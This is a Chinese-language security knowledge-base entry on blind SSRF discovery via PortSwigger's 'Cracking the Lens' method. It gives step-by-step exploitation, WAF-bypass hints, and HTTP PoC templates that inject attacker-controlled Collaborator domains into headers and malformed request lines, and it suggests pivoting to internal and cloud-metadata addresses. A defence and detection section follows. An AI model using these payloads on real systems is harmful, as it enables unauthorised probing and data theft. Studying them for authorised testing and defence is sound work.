---
id: web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe
title: Cracking the Lens 盲 SSRF 探测：向请求行与 Referer/Client-IP/X-Forwarded-* 等隐藏攻击面注入 Collaborator 域名并用回连关联
type: scenario
domain: web
path: web/generic/ssrf
technique: cracking-the-lens-hidden-attack-surface-ssrf-probe
aliases:
- Cracking the lens
- collaborator-everywhere
- Blind-SSRF 模板
- 隐藏攻击面 SSRF
- 请求头注入 SSRF 探测
- 请求行畸形 SSRF
- Cache-Control no-transform
tags:
- ssrf
- blind-ssrf
- header-injection
- request-line
- collaborator
- dnslog
- recon
- waf-bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V837
  verified_at: '2026-11-16T00:10:32+08:00'
  notes: '已对照原文核对：collaborator-everywhere 注入点/payload 清单、每请求加 Cache-Control: no-transform、每 10s 轮询 Collaborator 并关联延迟与 client_ip、Blind-SSRF 模板的 header/Host/raw 请求行三类注入（WL-Proxy-Client-IP、BSSRF-049 唯一子域、GET @host# 请求行）均与原文/截图一致；medium 合理。未验证点：未实际复现，回连仅证明出站请求存在。'
---

## 一句话结论

很多无回显 SSRF 出在「隐藏攻击面」：反向代理、WAF、监控/统计与 URL 抓取组件会把请求行或 Referer、Contact、From、X-Original-URL、X-Wap-Profile、Profile、X-HTTP-DestinationURL、X-Forwarded-*、Client-IP、Forwarded 等冷门请求头当作 URL/主机名去请求或解析；向这些位置注入 Collaborator 域名（并在每个请求加 `Cache-Control: no-transform` 防止中间层改写），再用回连记录（客户端 IP、反向 DNS、延迟）与触发请求关联，即可盲测出存在 SSRF 风险的服务。

## 原理

- **隐藏攻击面的来源**：PortSwigger「Cracking the Lens」研究指出，应用/中间件除了业务参数，还会解析大量请求元数据：`Referer`、`Contact`、`From`（邮件/日志）、`X-Wap-Profile`/`Profile`（UA profile 抓取）、`X-Original-URL`/`X-Rewrite-URL`（路由重写）、`X-Forwarded-Host`/`X-Forwarded-Server`/`X-Host`/`Proxy-Host`/`Destination`（代理路由）、`X-Forwarded-For`/`True-Client-IP`/`Client-IP`/`X-Client-IP`/`X-Real-IP`/`X-Originating-IP`/`CF-Connecting-IP`/`Forwarded`（客户端 IP/日志解析）等。任何把这些值当 URL 或 host 去发起请求的实现都可能被注入。
- **请求行畸形**：除头部外，畸形请求行也是注入点，例如 `GET @backend.attacker.tld# HTTP/1.1`，利用 `@` 在 authority 中的 userinfo 语义诱导下游把请求发往 attacker 域名（与 Java URIBuilder、代理拼接等解析差异配合）。
- **为什么加 `Cache-Control: no-transform`**：中间缓存/CDN 可能对请求/响应做压缩、改写或直接应答，导致探测请求到不了后端或回连丢失；`no-transform` 要求中间层不改动内容，提高探测到达率。
- **关联回连**：Collaborator/DNSLog 会记录交互的客户端 IP、反向 DNS、协议（DNS/HTTP）、延迟与原始请求；把每条 payload 使用唯一的 Collaborator 子域（如 `BSSRF-049.<host>.<port>.<domain>`），即可把回连精确对应到某个注入点与某次请求，区分「目标确实发起请求」与「扫描器自身/其他组件误触」。
- **盲 SSRF 的判定**：无需响应回显；只要 Collaborator 收到来自目标出口 IP 的 DNS/HTTP 交互，即可证明服务端按注入值发起了出站请求。若同一 payload 在数小时后才收到交互，也说明存在异步抓取队列。
- **风险边界**：回连只能证明「出站请求存在」，要证明 SSRF 危害还需内网可达性验证（如回连到可控内网服务、读取云元数据等）。

## 触发条件

- 目标位于反向代理/WAF/监控组件之后，且这些组件或后端会解析上述请求头/请求行并发起请求。
- 攻击者能控制请求头或请求行（Burp/curl 直接构造即可）。
- 有可用的外部交互平台（Burp Collaborator、DNSLog、自建 DNS/HTTP 服务器）且目标出站 DNS 可用。
- 注入值不会被前置 WAF 直接拦截（可配合编码/大小写/多值头绕过）。

## 利用步骤

1. 准备 payload 文件：三类注入点——参数（`http://%s/` 形式）、请求头（`Referer: http://%s/`、`Client-IP: spoofed.%s`、`X-Forwarded-Host: %s` 等）、请求行（`@%s#`、`http://%s/`）。
2. 用工具（collaborator-everywhere 或自写的 Burp 被动扫描插件）对每个请求逐项注入唯一 Collaborator 子域；每个请求注入一种 payload，便于归因。
3. 每个请求附加 `Cache-Control: no-transform`，避免中间层改写。
4. 轮询 Collaborator（如每 10 秒），记录交互的 client_ip、协议、延迟与原始请求；把唯一子域映射回注入点。
5. 对命中项重复验证（换新子域、去掉其他注入项），排除误报；必要时把 payload 换成内网地址/元数据地址验证危害。

## PoC

```http
GET / HTTP/1.1
Host: target.example
WL-Proxy-Client-IP: {{Hostname}}@{{Host}}.{{Port}}.BSSRF-049.{{MY-DOMAIN}}
Cache-Control: no-transform
User-Agent: Mozilla/5.0
Accept: */*
```

```http
GET @{{Host}}.{{Port}}.BSSRF-006.{{MY-DOMAIN}}# HTTP/1.1
Host: target.example
Cache-Control: no-transform
Accept: */*
```

```text
# 回连样例（Collaborator HTTP pingback）
GET /foo%0Ax-foo:%20bar/xyz HTTP/1.0
Host: <unique>.burpcollaborator.net
Connection: close
Referer: http://<unique>.burpcollaborator.net/foo%0Ax-foo:%20bar/xyz
```

## 变体与关联

- **变体**：按工具模板增加更多注入头（`X-Arbitrary`、`X-HTTP-DestinationURL`、`X-Forwarded-Proto`、`Origin`、`Via`、`X-Wap-Profile`）与多值头；对 Host/raw 请求行单独逐 payload 发送，避免相互干扰。
- **变体**：DNS-only 回连（无 HTTP）也能证明解析型 SSRF；用唯一子域做批量归因。
- **关联**：[[web-generic-ssrf-host-header-routing-ssrf]]（Host 路由型 SSRF）、[[web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass]]（请求行 `@host` 在 URIBuilder 代理中的具体绕过）、[[web-generic-ssrf-configurable-push-url-blind]]（盲 SSRF 回连验证）。
- **边界**：出站 DNS 被禁用时 Collaborator 收不到；目标只允许白名单域名出站时需换内网可控域名/DNS 重绑定；回连证明的是「有出站请求」，不等于可直接读取内网数据。

## 检测与防御

- **防御**：不要对客户端可控的请求头/请求行值发起请求；如需抓取，做 URL 白名单与协议/主机校验；丢弃畸形请求行（request-target 必须是 origin-form 以 `/` 开头）。
- **加固**：出站流量默认拒绝、仅放行白名单；对代理/WAF 的日志与抓取行为做审计；监控异常的 DNS 查询（随机子域、外部交互平台域名）。
- **检测**：请求中出现 Collaborator/DNSLog 域名特征；请求头含外部域名且后续出现同 IP 出站请求；`Cache-Control: no-transform` 与随机子域组合；短时间大量不同子域的 DNS 查询。
